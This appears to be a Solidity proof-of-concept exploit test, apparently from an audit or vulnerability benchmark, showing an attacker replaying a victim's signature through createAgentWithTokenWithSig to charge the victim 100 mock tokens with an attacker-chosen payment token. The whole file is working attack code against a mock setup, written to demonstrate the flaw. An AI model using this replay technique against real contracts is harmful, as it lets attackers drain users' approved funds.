// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_232_L10_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        // --- admin setup: payment token + cost ---
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // --- victim: signs a deployment request digest (intends the FREE
        // createProjectIDAndDeploymentRequestWithSig path, which uses the same digest) ---
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = vm.addr(0xBEEF);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        string memory prop = "ipfs://victim-proposal";
        string memory url = "https://app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // victim holds tokens and has approved the protocol (normal for paid agent creation)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // --- attack: attacker replays the victim's signature through
        // createAgentWithTokenWithSig, choosing tokenAddress themselves ---
        vm.prank(attacker);
        bytes32 reqId = blueprint.createAgentWithTokenWithSig(
            pid, prop, workerAddress, url, address(mockToken), sig
        );

        uint256 victimAfter = mockToken.balanceOf(victim);
        uint256 loss = victimBefore - victimAfter;

        // victim was charged 100e18 for an action they signed for the free path,
        // with the payment token chosen entirely by the attacker (not in the digest)
        assertEq(loss, 100e18, "victim not charged");
        assertTrue(reqId != 0, "agent not created");
        // agent created attributed to victim without their consent to pay
        (, , bytes32[] memory deps) = blueprint.getProjectInfo(pid);
        assertEq(deps.length, 1, "deployment not registered");

        // record the measured harm
        _impact("victim_loss", loss);
        _impact("amount", 100e18);
    }
}

